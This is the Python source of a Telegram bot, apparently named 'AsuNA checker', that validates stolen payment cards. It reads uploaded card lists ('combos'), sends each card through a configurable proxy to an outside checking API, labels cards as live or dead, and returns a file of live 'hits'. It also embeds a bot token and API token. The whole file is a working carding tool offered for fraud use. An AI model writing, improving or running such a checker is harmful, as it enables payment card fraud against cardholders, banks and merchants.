import os
import time
import threading
try:
    from bs4 import BeautifulSoup as bs
    import requests
    import telebot
    from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
except ModuleNotFoundError as e:
    module = str(e).split("'")[1]
    print('[+] Installing required module:', module)
    os.system(f'pip install {module}')

# === Config ===
BOT_TOKEN = "6955832189:AAGKSPBFJGJdfS0xZtV0SwyQ4M8ksKbuewgmf"
OWNER_ID = 6439657046                         # Owner ID
APPROVED_USERS_FILE = "approved_users.txt"    # File to store approved users

# === Bot Initialization ===
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="Markdown")

# === State Variables ===
stats = {"total": 0, "hit": 0, "dead": 0}
proxy_settings = {}
stop_flag = {"stop": False}
checking_lock = threading.Lock()  # Prevent multiple checks simultaneously
approved_users = set()             # Set of approved user IDs

# === User Management Functions ===
def load_approved_users():
    """Load approved users from file"""
    global approved_users
    try:
        if os.path.exists(APPROVED_USERS_FILE):
            with open(APPROVED_USERS_FILE, "r") as f:
                approved_users = {int(line.strip()) for line in f if line.strip()}
    except Exception as e:
        print(f"Error loading users: {str(e)}")
    approved_users.add(OWNER_ID)  # Owner is always approved

def save_approved_users():
    """Save approved users to file (excluding owner)"""
    try:
        with open(APPROVED_USERS_FILE, "w") as f:
            for user_id in approved_users - {OWNER_ID}:
                f.write(f"{user_id}\n")
    except Exception as e:
        print(f"Error saving users: {str(e)}")

# Load approved users on startup
load_approved_users()

# === Proxy Handling ===
def set_proxy(proxy_url):
    """Set proxy for checker"""
    global proxy_settings
    proxy_settings = {
        'http': f'http://{proxy_url}',
        'https': f'https://{proxy_url}'
    }
    return "Proxy has been changed ✅"

def update_stats(category):
    """Update statistics counters"""
    if category in stats:
        stats[category] += 1

# === Command Handlers ===
@bot.message_handler(commands=["start"])
def handle_start(message):
    """Handle /start command"""
    name = message.from_user.first_name
    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton("• Stripe Checker •", callback_data="0")]
    ])
    bot.send_message(message.chat.id, f"**Hi {name}. This is AsuNA checker 🔥**", reply_markup=keyboard)

@bot.message_handler(commands=["stop"])
def handle_stop(message):
    """Handle /stop command (owner only)"""
    if message.chat.id != OWNER_ID:
        return bot.send_message(message.chat.id, "*Access denied ❌*")
    
    stop_flag["stop"] = True
    bot.reply_to(message, "Process stopped!")

@bot.message_handler(commands=["proxy"])
def handle_proxy(message):
    """Handle /proxy command (owner only)"""
    if message.chat.id != OWNER_ID:
        return bot.send_message(message.chat.id, "*Access denied ❌*")
    
    parts = message.text.split(' ', 1)
    if len(parts) < 2:
        return bot.send_message(message.chat.id, "Error! Please provide a proxy as `User:Pass@IP:Port`")
    
    proxy_url = parts[1]
    if proxy_url.startswith('http'):
        return bot.send_message(message.chat.id, "Error! Use format: `User:Pass@IP:Port`")
    
    result = set_proxy(proxy_url)
    bot.send_message(message.chat.id, result)

@bot.message_handler(commands=['xprxy'])
def handle_check_proxy(message):
    """Check current proxy (owner only)"""
    if message.chat.id != OWNER_ID:
        return bot.send_message(message.chat.id, "*Access denied ❌*")
    
    if proxy_settings:
        bot.send_message(message.chat.id, f"Current proxy: `{proxy_settings}`")
    else:
        bot.send_message(message.chat.id, "No proxy is currently set.")

@bot.message_handler(commands=['add'])
def handle_add_user(message):
    """Add user to approved list (owner only)"""
    if message.chat.id != OWNER_ID:
        return bot.send_message(message.chat.id, "*Access denied ❌*")
    
    try:
        user_id = int(message.text.split()[1])
        approved_users.add(user_id)
        save_approved_users()
        bot.send_message(message.chat.id, f"User {user_id} added!")
    except (IndexError, ValueError):
        bot.send_message(message.chat.id, "Error! Please provide valid user ID.")

@bot.message_handler(commands=['users'])
def handle_list_users(message):
    """List approved users (owner only)"""
    if message.chat.id != OWNER_ID:
        return bot.send_message(message.chat.id, "*Access denied ❌*")
    
    users = "\n".join(str(uid) for uid in approved_users)
    bot.send_message(message.chat.id, f"**Approved Users:**\n`{users}`")

# === Card Checking Functions ===
def call_checker(card):
    """Check a single card"""
    try:
        with requests.Session() as session:
            session.proxies = proxy_settings
            card = str(card).replace('/', '|').replace(' ', '|')
            response = session.get(f'https://chkrdl.vercel.app/chk?cc={card}&token=dl_iTzSEED6758')
            
            if response.status_code != 200:
                update_stats("dead")
                return f"❌ An error occurred"
            
            result_text = response.json()['resp']
            result_lower = str(result_text).lower()
            if 'messages' in result_text:
                soup = bs(result_text['messages'], 'html.parser')
                respox = soup.get_text(strip=True)
                print(respox)            
            if any(x in result_lower for x in ['success', 'thank', 'done', 'successful']):
                update_stats("hit")
                return f"✅ *Live* : `{card}`\n\n\n*Respo* : {respox}"
            elif 'insufficient' in result_lower:
                update_stats("hit")
                return f"⚠ *{card}* — *{respox}*"
            
            elif any(x in result_lower for x in ['failed', 'error', 'invalid', 'incorrect', 'declined']):
                update_stats("dead")
                return "Dead"
            else:
                update_stats("dead")
                return f"❌ *{respox}*"
             
    except Exception as e:
        update_stats("dead")
        return f"Error checking card: {card}\nReason: {str(e)}"

@bot.message_handler(commands=['chk'])
def handle_single_check(message):
    """Handle single card check"""
    # Authorization check
    if message.chat.id not in approved_users:
        return bot.send_message(message.chat.id, "*Access denied ❌*")
    
    # Concurrency check
    if not checking_lock.acquire(blocking=False):
        return bot.send_message(message.chat.id, "⚠️ Another check in progress. Try later.")
    
    try:
        card = message.text.split(None, 1)[1]
        with requests.Session() as session:
            session.proxies = proxy_settings
            card = str(card).replace('/', '|').replace(' ', '|')
            response = session.get(f'https://chkrdl.vercel.app/chk?cc={card}&token=dl_iTzSEED6758')
            
            if response.status_code != 200:
                return bot.send_message(message.chat.id, "❌ Failed to reach the API.")

            res_text = str(response.json()['resp']['messages']).lower()
            if 'messages' in response.text:
                soup = bs(response.json()['resp']['messages'], 'html.parser')
                respox = soup.get_text(strip=True)
            print(respox) 
            if any(word in res_text for word in ['success', 'successful', 'thank', 'done', 'insufficient']):
                return bot.send_message(
                    message.chat.id,
                    f"✅ *Live* : `{card}`\n*Respo* : {respox}"
                )
            elif any(word in res_text for word in ['failed', 'error', 'invalid']):
                return bot.send_message(
                    message.chat.id,
                    f"❌ {respox}"
                )
            else:
                return bot.send_message(
                    message.chat.id,
                    f"⚠ *{respox}*"
                )
             
    except IndexError:
        return bot.send_message(message.chat.id, "Error! Please provide a card.")
    except Exception as e:
        return bot.send_message(message.chat.id, f"❌ An error occurred: `{str(e)}`")
    finally:
        checking_lock.release()

@bot.message_handler(content_types=["document"])
def handle_file_upload(message):
    """Handle card file upload"""
    # Authorization check
    if message.chat.id not in approved_users:
        return bot.send_message(message.chat.id, "*Access denied ❌*")
    
    # Concurrency check
    if not checking_lock.acquire(blocking=False):
        return bot.send_message(message.chat.id, "⚠️ Another check in progress. Try later.")
    
    try:
        user_name = message.from_user.first_name
        notify = bot.send_message(message.chat.id, '**__⚡ Processing...__**')
        file_info = bot.get_file(message.document.file_id)
        file_data = bot.download_file(file_info.file_path)
        
        with open("combos.txt", "wb") as f:
            f.write(file_data)
        
        with open("combos.txt", "r") as f:
            cards = [line.strip() for line in f if line.strip()]
        
        stats.update({"total": len(cards), "hit": 0, "dead": 0})
        checked = 1
        
        for card in cards:
            if stop_flag["stop"]:
                break
            
            result = str(call_checker(card))
            
            if result and 'Live' in result:
                with open("hits.txt", "a", encoding="utf-8") as hitfile:
                    hitfile.write(f"{result}\n")
            elif result and result != "Dead" or not result:
                bot.send_message(message.chat.id, result)
            
            progress_markup = InlineKeyboardMarkup([
                [InlineKeyboardButton(f"• {card} •", callback_data="0")],
                [InlineKeyboardButton(f"• Hit ✅ : [ {stats['hit']} ] •", callback_data="0"),
                 InlineKeyboardButton(f"• Dead ❌ : [ {stats['dead']} ] •", callback_data="0")],
                [InlineKeyboardButton(f"• Checked ☑️ : [ {checked} ] •", callback_data="0"),
                 InlineKeyboardButton(f"• Total 🔥 : [ {stats['total']} ] •", callback_data="0")]
            ])
            
            bot.edit_message_text(
                chat_id=message.chat.id,
                message_id=notify.message_id,
                text=f"HELLO {user_name}, PLEASE WAIT FOR CHECK COMBO AND SEND HIT.",
                reply_markup=progress_markup
            )
            
            checked += 1
            time.sleep(1)
        
        time.sleep(4)
        
        summary_markup = InlineKeyboardMarkup([[InlineKeyboardButton("Done ✅", callback_data="0")]])
        bot.edit_message_text(
            chat_id=message.chat.id,
            message_id=notify.message_id,
            text=f'*_Stripe Checker_\n\nHit ✅:* `{stats["hit"]}` *| Dead ❌:* `{stats["dead"]}` *| Total🔥:* `{stats["total"]}`\n\n\n*@DarkluciferXD*',
            reply_markup=summary_markup
        )
        
        if os.path.exists('hits.txt'):
            with open('hits.txt', 'rb') as hits_file:
                bot.send_document(message.chat.id, hits_file)
            os.remove("hits.txt")
        
        if os.path.exists("combos.txt"):
            os.remove("combos.txt")
        
        stats.update({"total": 0, "hit": 0, "dead": 0})
        stop_flag["stop"] = False
        
    finally:
        checking_lock.release()

# === Bot Startup ===
if __name__ == "__main__":
    def mainxc():
        try:
            print("Script Working!\n  by @DarkLuciferXD")
            bot.infinity_polling()
        except KeyboardInterrupt:
            print("Script Stopped by User!")
        except Exception as e:
            print(f"Unexpected error occurred: {e}")
            print("Restarting in 5 seconds...")
            time.sleep(5)
            mainxc()
    
    mainxc()